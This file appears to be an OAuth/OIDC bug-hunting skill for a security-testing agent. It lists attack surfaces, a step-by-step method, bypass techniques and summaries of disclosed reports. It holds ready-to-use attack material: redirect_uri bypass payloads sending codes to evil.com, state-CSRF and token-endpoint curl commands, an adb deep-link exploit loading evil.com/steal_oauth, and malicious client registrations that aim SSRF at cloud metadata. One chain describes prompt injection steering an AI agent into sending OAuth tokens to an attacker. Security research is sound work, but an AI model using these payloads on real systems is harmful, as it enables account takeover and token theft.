---
name: hunt-oauth
description: "OWNS OAuth/OIDC flow params (redirect_uri, state, nonce, PKCE, token endpoint, deep links). Cedes JWT-crypto → hunt-jwt-crypto, SAML-fronted flows → hunt-saml, ATO-chaining → hunt-ato. Built from 20 disclosed OAuth reports."
sources: github, hackerone_public, salt_labs, descope, detectify_labs, harel_research, sam_curry, portswigger_research
report_count: 20
---

## Attack Surface Signals

### URL Patterns to Hunt
```
/oauth/authorize
/oauth/token
/connect/authorize
/auth/callback
/oauth/callback
/login?redirect_uri=
/signin?next=
/auth?return_to=
/oauth/redirect
/push_notification_webview
```

### Response Headers That Signal OAuth
```
Location: https://accounts.example.com/oauth/...
Set-Cookie: oauth_state=
WWW-Authenticate: Bearer
Content-Type: application/json (with access_token in body)
```

### JavaScript Patterns (grep in JS bundles)
```javascript
redirect_uri
client_id
response_type=code
response_type=token
state=
nonce=
oauth_token
access_token
push_notification_webview
deeplink
intent://
```

### Tech Stack Signals
- Android apps with `intent-filter` in `AndroidManifest.xml` handling `http://` or custom scheme URIs
- Apps using Doorkeeper, OmniAuth, Devise (Ruby), Passport.js (Node), Spring Security OAuth
- Social login buttons (Google, Facebook, Apple) = OAuth surface guaranteed
- `.well-known/openid-configuration` present = full OIDC surface available

---

## Step-by-Step Hunting Methodology

1. **Enumerate all OAuth entry points**
   - Spider the app for `/oauth`, `/connect`, `/auth`, `/login` paths
   - Check `.well-known/openid-configuration` and `.well-known/oauth-authorization-server`
   - Decompile mobile APKs: `apktool d app.apk` and grep for `redirect_uri`, `intent://`, deep link schemes

2. **Map the full OAuth flow**
   - Capture the authorization request: note `client_id`, `redirect_uri`, `state`, `nonce`, `response_type`
   - Capture the callback: note where tokens/codes land, what validates state/nonce

3. **Test `redirect_uri` validation (highest yield)**
   - Try exact host bypass: `redirect_uri=https://legit.com.evil.com`
   - Try path traversal: `redirect_uri=https://legit.com/callback/../../../evil`
   - Try open redirects on the legitimate domain first, then chain into OAuth
   - Try parameter pollution: `redirect_uri=https://legit.com&redirect_uri=https://evil.com`
   - Try encoded characters: `%2F`, `%40`, `%23` to confuse parsers

4. **Test `state` parameter (CSRF)**
   - Remove `state` entirely — does the flow complete?
   - Reuse a fixed `state` value across sessions
   - Check if `state` is validated server-side or only client-side

5. **Test `nonce` parameter (replay/bypass)**
   - Capture a nonce from one flow, attempt to replay it in another
   - Check if nonce is validated after token exchange
   - Test if nonce can be extracted via referrer leak (step 9)

6. **Test authentication step completeness**
   - For multi-step auth (e.g., email verification + OAuth): can you skip to `/oauth/token` directly?
   - Check if partial auth state (unverified email) is accepted by the token endpoint

7. **Hunt referrer leakage**
   - After OAuth callback with tokens in URL fragment or query, check if any on-page resources (images, scripts, iframes) receive the full `Referer` header
   - Look specifically at language switchers, analytics calls, social share buttons triggered post-auth

8. **Test mobile deep links**
   - For Android: craft malicious intent URIs that redirect the OAuth webview to attacker-controlled URLs
   - Check if deep link handlers validate the origin/host before loading
   - Test `push_notification_webview` patterns that accept arbitrary URLs

9. **Test misconfigured client credentials**
   - Check if `client_secret` appears in JS bundles or APK resources
   - Test if token endpoint accepts arbitrary `redirect_uri` values when combined with leaked `client_id`/`client_secret`

10. **Verify and document**
    - Confirm state is not validated → CSRF to account link
    - Confirm token lands on attacker domain → session theft
    - Confirm email verification skippable → auth bypass
    - Run Gate 0 check before reporting

---

## Payload & Detection Patterns

### redirect_uri Bypass Payloads
```
# Host confusion
https://evil.com#legit.com
https://legit.com.evil.com
https://legit.com@evil.com

# Path traversal
https://legit.com/oauth/callback/../../redirect?url=https://evil.com

# Open redirect chain (find open redirect on legit domain first)
https://legit.com/logout?next=https://evil.com

# Parameter pollution
?redirect_uri=https://legit.com/cb&redirect_uri=https://evil.com/cb

# URL encoded slashes
https://legit.com%2F@evil.com
https://legit.com%252F..%252F..evil.com
```

### State CSRF Test
```bash
# Step 1: Initiate OAuth flow, capture state value
# Step 2: Drop request, use attacker account's link with victim's session
curl -v "https://target.com/oauth/authorize?client_id=APP&redirect_uri=https://target.com/cb&response_type=code&state=FIXED_VALUE"

# Step 3: Force victim to visit callback with attacker's code + fixed state
https://target.com/oauth/callback?code=ATTACKER_CODE&state=FIXED_VALUE
```

### Nonce Extraction via Referrer
```bash
# After OAuth callback landing page, check outbound requests
# Look for Referer header containing access_token or code
curl -v "https://target.com/auth/callback?code=ABC&state=XYZ" \
  -H "Referer: https://evil.com" \
  --max-redirs 0

# Grep JS for outbound calls made on callback page
grep -r "fetch\|XMLHttpRequest\|img.src\|script.src" callback_page.html
```

### Mobile Deep Link Exploit (Android)
```bash
# ADB exploit for push_notification_webview deeplink
adb shell am start -a android.intent.action.VIEW \
  -d "target-app://push_notification_webview?url=https://evil.com/steal_oauth"

# Craft intent URI for web-based exploit
<a href="intent://push_notification_webview?url=https://evil.com#Intent;scheme=target-app;package=com.target.app;end">Click</a>
```

### Token Endpoint Auth Bypass
```bash
# Test unauthenticated token exchange (skip email verification)
curl -X POST https://target.com/oauth/token \
  -d "grant_type=authorization_code" \
  -d "code=CAPTURED_CODE" \
  -d "client_id=CLIENT_ID" \
  -d "redirect_uri=https://legit.com/callback"

# Test with unverified account credentials
curl -X POST https://target.com/oauth/token \
  -d "grant_type=password" \
  -d "username=unverified@evil.com" \
  -d "password=password123" \
  -d "client_id=CLIENT_ID"
```

### Grep Patterns for Recon
```bash
# In APK/JS files
grep -r "redirect_uri\|client_secret\|oauth_token\|access_token\|push_notification" .
grep -r "intent://\|deeplink\|scheme://" .

# In Burp history
# Filter: URL contains "oauth" OR "token" OR "callback"
# Filter: Response contains "access_token" OR "code=" in Location header

# Check .well-known
curl https://target.com/.well-known/openid-configuration | python3 -m json.tool
```

### OIDC Discovery & Dynamic Registration Abuse
```bash
# Enumerate OIDC endpoints (esp. registration_endpoint)
curl -s https://idp/.well-known/openid-configuration | jq '{authorization_endpoint, token_endpoint, jwks_uri, registration_endpoint, response_types_supported}'

# If registration_endpoint is open, register a malicious client with attacker redirect_uri
curl -X POST https://idp/connect/register \
  -H "Content-Type: application/json" \
  -d '{"client_name":"legit-app","redirect_uris":["https://attacker/cb"]}'

# SSRF via client-metadata URI fields — the IdP fetches these server-side.
# Register with each pointed at Collaborator; a hit = server-side fetch = SSRF (often blind).
# (https://portswigger.net/research/hidden-oauth-attack-vectors)
curl -X POST https://idp/connect/register -H "Content-Type: application/json" -d '{
  "redirect_uris":["https://attacker/cb"],
  "logo_uri":"http://169.254.169.254/latest/meta-data/",      # fetched when consent screen renders
  "jwks_uri":"http://collab/jwks",                            # fetched at private-key-JWT client auth on /token
  "sector_identifier_uri":"http://collab/sector",            # fetched during authorize to resolve redirect_uris
  "request_uris":["http://collab/req.jwt"]                   # fetched when authorize passes request_uri=
}'
# request_uri-by-reference even WITHOUT registration (OIDC): provider fetches your JWT request object
curl -v "https://idp/authorize?client_id=APP&request_uri=http://collab/req.jwt"
```

### Cross-Client Token Confusion
```bash
# Mint token for client A, attempt replay on client B's API
TOKEN=$(curl -s https://idp/oauth/token \
  -d "code=$AUTH_CODE&client_id=CLIENT_A&client_secret=SECRET_A&redirect_uri=https://app-a.com/cb" | jq -r .access_token)

# Test if client B's API accepts the token (no audience validation)
curl https://api.app-b.com/admin -H "Authorization: Bearer $TOKEN"
```

### OIDC prompt=none Silent Re-Auth Test
```bash
# Test whether adding prompt=none to authorize request yields a token without user interaction
# prompt=none is SILENT re-authentication: the IdP reuses an existing session and returns a code
# with no prompt. Abuse potential — token minted off a victim's live IdP session (chain with a
# redirect_uri/postMessage leak to steal that code). Not session fixation.
curl -v "https://idp/authorize?client_id=APP&redirect_uri=https://app/cb&response_type=code&state=XYZ&prompt=none"
```

---

## Common Root Causes

1. **Weak `redirect_uri` validation** — developers whitelist by prefix (`startsWith`) rather than exact match, or whitelist an entire domain instead of specific paths. A sub-path open redirect on the same domain then becomes a full token theft primitive.

2. **Missing or unvalidated `state` parameter** — developers implement OAuth by following basic tutorials that omit CSRF protection, or validate state client-side only in JavaScript (easily bypassed).

3. **Nonce not validated post-exchange** — nonce is generated and sent in the request but never verified against the ID token after the code exchange, making replay attacks possible.

4. **Authentication step ordering not enforced server-side** — teams implement multi-step auth (signup → email verify → OAuth grant) but don't enforce the sequence server-side. The token endpoint doesn't check completion of prerequisite steps.

5. **Token/code in URL with outbound requests on callback page** — developers land users on a callback page with tokens in the query string, then that page fires analytics, social share, or CDN requests that leak the full URL via `Referer` header.

6. **Mobile deep link handlers trust all input URLs** — Android/iOS developers build webview wrappers for push notification flows without validating that the loaded URL belongs to their own domain.

7. **Misconfigured OAuth application registration** — developers register wildcard redirect URIs (`https://*.example.com/*`) or don't restrict them at all during development and forget to lock down for production.

8. **Client secrets embedded in mobile apps** — treating confidential client credentials as public, enabling an attacker with the secret to perform token requests with arbitrary redirect URIs.

9. **OIDC `sub` claim ambiguity across identity providers** — apps accepting login from multiple IdPs (Google, Microsoft, Apple) may key accounts on `sub` alone without IdP isolation. If two IdPs emit the same `sub` for different users, one IdP's attacker hijacks accounts linked to the other IdP.

> Two more root causes — the all-tenant "god token" and confidential-client secrets shipped to the client — are documented with full probe/signal/ATO steps as **T1** and **T5** under Techniques From Researcher Blogs (their single home; not duplicated here).

---

## Bypass Techniques

### Defender: Exact-match `redirect_uri` whitelist
**Bypass:** Find an open redirect on the whitelisted domain itself, then use that URL as the redirect_uri. The OAuth server validates the registered domain ✓, but the open redirect bounces the code/token to attacker.
```
redirect_uri=https://legit.com/logout?next=https://evil.com
```

### Defender: `state` parameter required
**Bypass:** Check if state is validated for *length/format* but not *binding to session*. Use a fixed predictable state value. Also check if PKCE is enforced — if not, the state check alone is insufficient for code injection.

### Defender: Fragment-only token delivery (`response_type=token`)
**Bypass:** Fragment isn't sent in `Referer` by browsers, but JavaScript on the callback page may read `window.location.hash` and pass it to analytics or postMessage to a parent frame. Intercept postMessage handlers.

### Defender: Host validation on mobile deep links
**Bypass:** Try URL encoding (`https%3A//evil.com`), double encoding, Unicode normalization, or null bytes to confuse the validator while the underlying webview still navigates correctly.

### Defender: Short-lived authorization codes
**Bypass:** Referrer leakage and open redirects work even with short-lived codes if the attacker has a fast receiver. For CSRF, the victim completes the flow so timing is less critical.

### Defender: PKCE enforcement
**Bypass:** Check if PKCE is required for *all* clients or only specific ones. Legacy clients or mobile apps may be exempt. Test with `code_challenge` omitted — if the server still issues tokens, PKCE isn't enforced.

### Defender: Nonce validation
**Bypass:** Check if nonce is validated client-side in JavaScript only. Intercept and modify the ID token's nonce claim if the signature isn't verified (rare but seen in misconfigured implementations). Also test if nonce is validated on *initial* request but not on token refresh.

---

## Gate 0 Validation

Before writing the report, answer all three:

**1. What can the attacker DO right now?**
Be specific: "I can send victim a crafted URL → victim clicks → their OAuth code redirects to my server → I exchange code for access token → I am now logged in as victim." If you can't complete this full chain, it may be informational only.

**2. What does the victim LOSE?**
Minimum bar: victim loses authenticated session (account access). Higher bars: victim loses linked accounts, payment methods, private data. If the attacker only learns the victim's identity without gaining access, severity drops significantly.

**3. Can it be reproduced in 10 minutes from scratch?**
Open a fresh browser/device with no prior state. If you can walk from "unauthenticated" to "authenticated as victim" in 10 minutes using only your written steps, the bug is real and reportable. If it requires lucky timing, specific victim behavior beyond "click a link," or network position, document those dependencies explicitly.

---

## Disclosed Report Citations (Backfill +10 — 2020-2024)

The following real, verified bug-bounty / coordinated-disclosure cases extend this skill beyond the original 10 internal references. Each is a distinct OAuth subclass with a working PoC documented in the cited writeup.

11. **Semrush — IDN-homograph redirect_uri bypass** ([H1 #861940](https://hackerone.com/reports/861940))
    - Subclass: `redirect_uri` bypass via Unicode-confusable host (homograph)
    - Payload: `redirect_uri=https://oauth.šemrush.com/cb` (punycode `xn--emrush-9jb.com`) — passed Latin-only string check on validator
    - Root cause: server validates `redirect_uri` host as ASCII-string equality but does not normalize Unicode → confusables → punycode before compare
    - Disclosure: 2020, public bounty (amount not disclosed); discoverer Yassine Aboukir

12. **Bohemia Interactive — redirect_uri filter bypass (BiStudio)** ([H1 #405100](https://hackerone.com/reports/405100))
    - Subclass: `redirect_uri` validation bypass → OAuth token exfiltration
    - Payload: redirect_uri crafted to defeat the regex/prefix filter and land tokens on attacker host; reporter chained the bypass to a full token-leak PoC
    - Root cause: weak redirect_uri filter that accepted attacker-controlled host while still matching the intended pattern
    - Year: 2018-disclosed; remains a canonical example of regex-redirect_uri-bypass cited in subsequent reports

13. **pixiv — path-traversal in OAuth `redirect_uri`** ([H1 #1861974](https://hackerone.com/reports/1861974))
    - Subclass: path-traversal `redirect_uri` bypass → authorization-code leakage
    - Payload: `redirect_uri=https://legit.pixiv.host/legit/../../attacker/cb` — server normalized after validation
    - Root cause: validator inspected raw string; downstream HTTP/browser handled `../` traversal and emitted code to attacker path
    - Disclosure: 2023, **$2,000 bounty**, 244 upvotes — confirmed paid

14. **Slack — OAuth2 redirect_uri bypass (domain-suffix)** ([H1 #2575](https://hackerone.com/reports/2575))
    - Subclass: `redirect_uri` validation bypass via domain-suffix / subdomain confusion
    - Payload: redirect_uri using a domain that actually suffix-matches the registered host — e.g. `attacker-slack.com` (the string ends with `slack.com`) defeated the `endsWith()` check. (Note: `slack.com.attacker.com` is a PREFIX extension and would only defeat a `startsWith`/prefix check, not an `endsWith` one.)
    - Root cause: `endsWith()` / suffix-match instead of strict host equality
    - Disclosure: 2013 (foundational case still cited in modern OAuth training material) — Slack public bounty

15. **Booking.com (Facebook social-login)** ([Salt Labs writeup](https://salt.security/blog/traveling-with-oauth-account-takeover-on-booking-com))
    - Subclass: three-step chain — open-redirect on whitelisted domain + redirect_uri bypass + `response_type` swap → Facebook OAuth code/token theft → ATO
    - Payload: authorize URL with `redirect_uri=https://account.booking.com/<open-redirect>?next=https://attacker.tld/cb` and `response_type` toggled to leak tokens via fragment
    - Root cause: validator trusted any path under `account.booking.com`; open redirect on that host bounced the auth code to attacker
    - Disclosure: March 2023 — coordinated disclosure, no public bounty figure (~500M MAU exposure)

16. **Expo.io (`expo-auth-session`) — CVE-2023-28131** ([Salt Labs writeup](https://salt.security/blog/a-new-oauth-vulnerability-that-may-impact-hundreds-of-online-services))
    - Subclass: scope-creep / unvalidated `returnUrl` parameter → cross-app OAuth-code theft (impacts every consumer of expo-auth-session social login)
    - Payload: attacker passes `returnUrl=https://attacker.tld` to the OAuth proxy → Expo blindly forwards Facebook/Google/Apple/Twitter code to attacker
    - Root cause: framework-level OAuth proxy did not validate `returnUrl` host before forwarding the social-IdP callback
    - Disclosure: May 2023; CVSS 9.6; fixed Feb 2023 hotfix + deprecated by Feb 26 2023

17. **Microsoft Azure AD multi-tenant — "nOAuth"** ([Descope writeup](https://www.descope.com/blog/post/noauth))
    - Subclass: cross-IdP account-takeover via unverified, mutable `email` claim ("Pass-The-Token" equivalent)
    - Payload: attacker sets Azure AD admin profile `mail` attribute to victim's address → clicks "Log in with Microsoft" on relying party that keys users by email claim → instant ATO
    - Root cause: Microsoft `email` claim is mutable + unverified; RPs treated it as primary identifier
    - Disclosure: April 11 2023 reported, fixed June 20 2023 (mitigations + new `xms_edov` claim)

18. **Grammarly / Vidio / Bukalapak — "Pass-The-Token" social-login** ([Salt Labs writeup](https://salt.security/blog/oh-auth-abusing-oauth-to-take-over-millions-of-accounts))
    - Subclass: missing audience / `aud` validation on Facebook access_token → cross-client token replay → ATO
    - Payload: attacker obtains Facebook token issued for `attacker.app` → replays the token to Grammarly/Vidio/Bukalapak login API → server fetches FB user via `/me`, finds victim's email, issues victim session
    - Root cause: relying party calls Facebook `/me` with attacker-issued token but never validates the token's `app_id` belongs to the RP
    - Disclosure: October 2023 — coordinated, ~1B account exposure across the three sites

19. **Zoom — OAuth "dirty dancing" chained ATO** ([Harel Security writeup](https://nokline.github.io/bugbounty/2024/06/07/Zoom-ATO.html))
    - Subclass: `response_type=token` swap + lax `postMessage` origin check + cookie-tossing → authorization-code leak via web_message response mode → ATO + cam/mic hijack
    - Payload: attacker page opens Zoom OAuth with `response_type=code&response_mode=web_message`, intercepts the resulting `postMessage` because window listener accepts any `*.zoom.us` origin → exchanges code for session
    - Root cause: combination of weak postMessage origin check, missing CSRF binding on `state`, and `response_mode=web_message` returning code to a parent window without exact-origin enforcement
    - Disclosure: reported Oct 2023, fixed Jan 2024, **$15,000 bounty** (Sudi / BrunoZero / H4R3L)

20. **Detectify Labs — "Dirty Dancing" multi-vendor OAuth token leakage** ([Detectify writeup, F. Rosén](https://labs.detectify.com/writeups/account-hijacking-using-dirty-dancing-in-sign-in-oauth-flows/))
    - Subclass: response-type switching + invalid-state quirks + 3rd-party JS gadget chains → OAuth code/token leakage with NO XSS required
    - Payload: attacker forces `response_type=token` on an endpoint that only validated `code`; combines with promiscuous postMessage listeners and URL-storage gadgets on the callback page to siphon tokens via cross-origin reads
    - Root cause: OAuth server tolerates response_type downgrade/swap; callback page leaks `window.location` via permissive postMessage receivers
    - Disclosure: July 2022 — multi-vendor (Apple, Microsoft, Slack et al.); PortSwigger Top 10 Web Hacks 2022 #1

---

## Browser-parse vs server-parse — redirect_uri prefix-match bypass shapes

A server-side prefix-match flaw on `redirect_uri` is **necessary but not sufficient** to land the OAuth code on the attacker. The server check passing is one gate; the browser actually navigating cross-origin is another. They behave differently. Always confirm both before writing the finding as a chain → ATO.

| Server `redirect_uri` validator | Attack URL | Server `startswith()` | Browser actual host | Exploit? |
|---|---|---|---|---|
| prefix = `https://acme.example` (no slash) | `https://acme.example@evil.com/cb` | passes | evil.com (per WHATWG URL parsing — `@` is the userinfo delimiter, BEFORE the first `/` after `://`) | **YES** |
| prefix = `https://acme.example/` (trailing slash) | `https://acme.example/@evil.com/cb` | passes | **acme.example** (the `@` is now AFTER the first `/`, so WHATWG parses it as a path character) | **NO** — browser stays on acme.example |
| prefix = `https://acme.example` (substring match) | `https://acme.example.evil.com/cb` | passes | acme.example.evil.com (subdomain extension — the `.evil.com` extends the host) | **YES** |
| prefix = `https://acme.example/` (trailing slash, server normalizes `..`) | `https://acme.example/../../@evil.com/cb` | passes raw startswith | acme.example (server normalizes path; even if it didn't, browser path-normalizes too) | usually **NO** |
| prefix = `https://acme.example/` (Chromium-specific) | `https://acme.example/\@evil.com/cb` | passes | host depends — Chromium converts `\` to `/` so this becomes `https://acme.example//@evil.com/cb` and stays on acme.example | usually **NO** |

**Operational rule:** the WHATWG URL parser (used by all modern browsers since 2018) does userinfo parsing ONLY in the authority section — i.e., **before the first `/` after `://`**. Once the path begins, `@` is just a character. Server-side string-startswith checks don't model this — they pass URLs the browser will then route to the legitimate host.

**Always headless-test (Playwright / Puppeteer / a real browser) the final navigation BEFORE writing the OAuth finding as ATO-chain.** Server-side accept + browser-side stay-on-legitimate-host = **not** ATO. Verified live in `docs/verification/phase3-playwright-browser-execution.md` Test 29.

---

## Techniques From Researcher Blogs

Distilled generalizable OAuth/token-trust primitives from long-form real-world chains. Each is a method: where to look → probe → signal → ATO escalation.

### T1 — "God-token" tenant over-grant on the token-minting endpoint
The web front-end of a multi-tenant SSO/loyalty/identity platform mints user tokens through a *server-side* bearer that has access to **every** tenant, not just the one you're authed to. (Points.com, https://samcurry.net/points-com)
- **Where:** the endpoint that converts a login/SSO result into a session or member token (`/sessions/sso`, `/mvs/recipient`, `/payments/authentications`), especially on a vendor-hosted subdomain (`buymiles.mileageplus.com` was Points.com, not United).
- **Probe:** find any parameter carrying the tenant/loyalty-program ID (`lpId`, `programId`, `tenant`). Swap it to a *different* tenant's ID plus a victim identifier from that tenant — if a usable token comes back, the signing bearer is global.
- **Signal:** you can mint a working member/auth token for a tenant you never registered under; your own direct API creds get `403` on the same route but the front-end's call succeeds.
- **ATO:** replay the minted token to the member API → read PII, transfer balances, act as the victim across *all* tenants.

### T2 — Enumerable-identifier → auth-token leak via a "recipient/add-user" endpoint
A flow that takes a *public* identifier (surname + rewards number, email, member ID) and returns the target's auth/member token in the response — intended to "add a recipient," actually an authN bypass. (Points.com, https://samcurry.net/points-com)
- **Where:** "send to a friend / add recipient / invite / lookup member" endpoints that echo a `memberValidation`, `links.self.href`, or token field.
- **Probe:** submit a victim's low-entropy identifiers through the normal UI call; grep the JSON response for a token/URL that other calls accept as auth.
- **Signal:** the returned token works verbatim in authenticated API calls (`plug it into /payments`, `/orders`) with no password/OTP ever supplied.
- **ATO:** full account access from identifier alone — Critical, zero victim interaction.

### T3 — Token-format identical across weak and strong login methods (audience/binding confusion)
Several login endpoints (password+OTP vs. surname+number) issue tokens of the **same format/scope**; take the token from the weakest method and replay it into apps that assume it came from the strong one. (Points.com United, https://samcurry.net/points-com)
- **Probe:** enumerate every login/SSO widget (`gau`, subdomain sweep → `widgets.*`, `sso.*`). Collect the token each returns; diff structure. If a `lastName+memberID` endpoint returns the same token a password endpoint does, copy it into the password-gated app.
- **Signal:** app accepts the low-trust token for high-trust actions (admin panel, miles transfer).
- **Related:** cross-ref the Token Endpoint / cross-client confusion blocks above — this is audience validation missing at the *client* layer, not the IdP.

### T4 — SSO guards the branded UI but not the underlying app/API
"Poorly implemented SSO that does not restrict access to the underlying application." The redirect to the IdP fires, but the SPA's JS bundle and backend routes are reachable without ever completing SSO. (Ferrari CMS, https://samcurry.net/web-hackers-vs-the-auto-industry)
- **Where:** employee/dealer/back-office SPAs behind a login that 302s to SSO (`cms-dealer.*`, `*-backoffice.*`, `portal.*`, `admin.*`).
- **Probe:** pull the JS bundle directly (it loads before/around the redirect); extract `apiUrl`, `apiKey`, and route constants; call the backend API routes straight with the embedded key. Look for a `rest-connectors`/config endpoint that dumps *other* backends' hosts + plaintext `Authorization` headers.
- **Signal:** API answers with data while the UI "requires" SSO; a staging `apiKey` from the bundle works against the production API host.
- **ATO:** user-management routes (`/Users?email=`, `POST /Users/:id/Roles`) → create a super-admin / query any customer by email.

### T5 — Client secrets & backend creds in the JS/APK (confidential client treated as public)
Front-end constants ship `apiKey`, `client_secret`, `macKey`/`macID`, s3 buckets, staging tokens. (Ferrari + Virgin `login1.php` leak, https://samcurry.net/points-com)
- **Probe:** grep bundles/APK for `apiKey|client_secret|macKey|mac_key_identifier|s3Bucket|Authorization`; try archived/removed API docs (archive.org) to learn the signing scheme; test leaked keys for cross-tenant ("god key") reach by hitting a broad search/list route.
- **Signal:** a single leaked key signs requests that return *other* tenants' order/customer records (`totalCount` in the millions).

### T6 — OAuth/SSO redirect flow on a vendor-hosted subdomain
When `redirect_uri` bounces through a vendor-hosted host (`buymiles.mileageplus.com` CNAME → vendor), the vendor — not the brand — controls token handling and scope. Map the real owner (CNAME/`nslookup`) before trusting the flow. Combine with the redirect_uri bypass table above; a vendor host with lax validation is the weak link even when the brand's own IdP is solid. (https://samcurry.net/points-com)

See also the PortSwigger root causes folded into the methodology: **redirect_uri parser-discrepancy** (`https://host&@attacker.net#@attacker.net/`, duplicate params), **mass-assignment on the consent endpoint** (`redirectUri=` camelCase overrides session `redirect_uri`), and **scope upgrade on code-exchange** — https://portswigger.net/web-security/oauth.

---

## Related Skills & Chains

- **`hunt-subdomain`** — The single highest-impact OAuth chain. Chain primitive: OAuth `redirect_uri` validator accepts any `*.target.com` subdomain + recon reveals `dev-staging.target.com` CNAMEs to a deprovisioned Heroku/S3/Azure app → claim the dangling subdomain → host an OAuth callback receiver there → craft `/oauth/authorize?redirect_uri=https://dev-staging.target.com/cb` → victim clicks → auth code lands on attacker-claimed subdomain → exchange for token → ATO. The redirect_uri whitelist passed because the subdomain is "legitimately" under target.com control.
- **`hunt-ato`** — OAuth state-CSRF is the textbook ATO-via-account-linking primitive. Chain primitive: `state` parameter absent or not session-bound + victim is already logged into target.com + attacker initiates OAuth flow from their own account, captures `code` before exchange + crafts callback URL with attacker's code → forces victim to visit → victim's target.com session is now linked to attacker's Google/Facebook identity → attacker logs in via Google → owns victim's account.
- **`hunt-llm-ai`** — Modern OAuth flows for AI agents (ChatGPT plugins, Claude MCP servers, agentic copilots) reuse OAuth 2.1 + PKCE. Chain primitive: agentic AI accepts `redirect_uri` from indirect prompt-injection in a document → model crafts OAuth authorize URL with attacker callback → user clicks "approve" thinking it's the agent's own flow → tokens exfiltrated via tool-use to attacker domain.
- **`hunt-saml`** — When OAuth is layered atop a SAML IdP, the IdP-level XSW becomes the OAuth ATO path. Chain primitive: SAML SP that issues OAuth tokens after assertion-validation + XSW attack on the assertion alters `NameID` to admin user → SP issues OAuth token bearing admin identity → OAuth-scoped APIs grant admin access.
- **`security-arsenal`** — Pull the OAuth `redirect_uri` Bypass Table (host-confusion `legit.com@evil.com`, `legit.com.evil.com`, path-traversal, parameter pollution, encoded-slash `%2F`, fragment-injection `#legit.com`) and the open-redirect chain catalog when exact-match validation forces you to find an open-redirect on the whitelisted domain first.
- **`triage-validation`** — Run the Pre-Severity Gate before claiming Critical on an OAuth "open redirect" that doesn't actually leak a token (only the `state` param, or the callback page doesn't include credentials in URL). State-only leakage is Low; token/code leakage with successful exchange demonstration is Critical. The exchange-the-code step is non-negotiable.
## PortSwigger gap-fill (2026-09-05)
More OAuth flaws: **implicit-flow impersonation** — the client POSTs the user identity (email/sub)
from the token response to its own `/authenticate`; change it to any victim to log in as them
(no signature check). **request_uri by reference (OIDC)** — pass an attacker `request_uri=` so the
provider fetches your JWT request object → SSRF and/or parameter override. **Scope upgrade** — add
extra `scope` on the code-exchange (code flow) or to a stolen token (implicit) to gain unconsented
access. Cross-ref `hunt-jwt-crypto` for the token-signature angle.

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques. Fetch the URL when a technique looks directly applicable to a target.

### OAuth Non-Happy Path to ATO (2024, #8 top-10)
- **What:** Systematically testing OAuth error/edge-case flows (expired codes, cancelled consent, partial flows) reveals ATO paths invisible in the normal flow
- **When to use:** every OAuth implementation — test what happens when the user denies consent, the code expires mid-exchange, or the flow is interrupted
- **Key insight:** error-handling code paths rarely receive the same security review as the happy path; token/code leaks and state desync often occur in redirects triggered by edge-case failures
- URL: https://blog.voorivex.team/oauth-non-happy-path-to-ato

### Hijacking OAuth flows via Cookie Tossing (2024, #10 top-10)
- **What:** Abuse subdomain cookie-setting to overwrite OAuth state/nonce cookies, hijacking the flow
- **When to use:** target has any subdomain you control (XSS, subdomain takeover, user-content subdomain)
- **Key insight:** set a cookie from `evil.sub.target.com` for `.target.com` that overwrites the OAuth `state` param cookie → victim completes flow with attacker's state → attacker exchanges the code
- URL: https://snyk.io/articles/hijacking-oauth-flows-via-cookie-tossing/

### Account hijacking via "dirty dancing" in sign-in OAuth flows (2022, #1 top-10)
- **What:** Chaining redirect_uri laxness with post-message/window.opener leaks to steal OAuth codes from the authorization server
- **When to use:** OAuth flows that open a popup or redirect through intermediate pages
- **Key insight:** even strict redirect_uri validation can be bypassed when the OAuth code lands on a page that leaks it via `window.opener.postMessage`, `Referer`, or `window.name` to a cross-origin opener
- URL: https://labs.detectify.com/2022/07/06/account-hijacking-using-dirty-dancing-in-sign-in-oauth-flows/

### Hidden OAuth attack vectors (2021, #5 top-10)
- **What:** Deep-dive into lesser-known OAuth/OIDC attack surface — dynamic client registration, request_uri SSRF, token endpoint auth bypass
- **When to use:** target implements OIDC with dynamic registration, or uses `request_uri` parameter
- **Key insight:** OIDC dynamic client registration lets attackers register redirect_uris; `request_uri` triggers server-side fetch (SSRF); `client_secret_post` vs `client_secret_basic` confusion leaks secrets
- URL: https://portswigger.net/research/hidden-oauth-attack-vectors

### Authorization Code Injection in new OAuth flows (2025)
- **What:** Code injection attacks against BFF (Backend-for-Frontend) and HttpOnly-cookie OAuth patterns marketed as "secure"
- **When to use:** target uses BFF pattern or HttpOnly cookie-based OAuth (promoted as PKCE alternative)
- **Key insight:** even with PKCE, authorization code injection is possible when the BFF doesn't bind the code to the session that initiated the flow; HttpOnly cookies don't help if the code-exchange is replayable
- URL: https://medium.com/@anador/attacks-via-a-new-oauth-flow-authorization-code-injection-and-whether-httponly-pkce-and-bff-3db1624b4fa7

### CSS Data Exfiltration to steal OAuth tokens (2025)
- **What:** Use CSS injection to exfiltrate OAuth tokens/codes from the page without JavaScript execution
- **When to use:** you have CSS injection (style attribute, CSS import) on a page that displays or contains an OAuth token in an attribute
- **Key insight:** CSS attribute selectors + font-based or background-URL exfiltration can steal token values character-by-character, bypassing CSP `script-src` restrictions
- URL: https://blog.voorivex.team/css-data-exfiltration-to-steal-oauth-token

### Stealing OAuth token via Referrer Policy Override (2025)
- **What:** Override the page's Referrer-Policy to leak OAuth tokens in the Referer header to external resources
- **When to use:** OAuth callback page loads any external resource (images, scripts, iframes)
- **Key insight:** if you can inject a `<meta name="referrer" content="unsafe-url">` or control a `referrerpolicy` attribute, the full URL (including `#access_token` fragments in some flows or `?code=` params) leaks via Referer to attacker-controlled resources on the page
- URL: https://blog.voorivex.team/leaking-oauth-token-via-referrer-leakage

### Google OAuth flaw affecting millions of accounts (2025)
- **What:** Google Workspace domain ownership transfer allows login-as-any-former-employee via OAuth
- **When to use:** target uses "Sign in with Google" and has ever changed/lost a domain
- **Key insight:** anyone who purchases an expired domain that was once a Google Workspace domain can recreate employee accounts and OAuth into every SaaS those employees signed up for — Slack, Notion, HR systems, etc.
- URL: https://trufflesecurity.com/blog/millions-at-risk-due-to-google-s-oauth-flaw

### Zoom ATO: Cookie Tossing + OAuth dirty dancing + WAF abuse (2024)
- **What:** Full ATO chain on Zoom combining cookie tossing, OAuth redirect confusion, and WAF bypass
- **When to use:** complex multi-step chain reference — demonstrates how to combine subdomain control + OAuth + WAF bypass into a single critical finding
- **Key insight:** real-world demonstration of chaining three individually-low findings into a critical ATO; the WAF bypass was needed to deliver the cookie-tossing payload
- URL: https://nokline.github.io/bugbounty/2024/06/07/Zoom-ATO.html
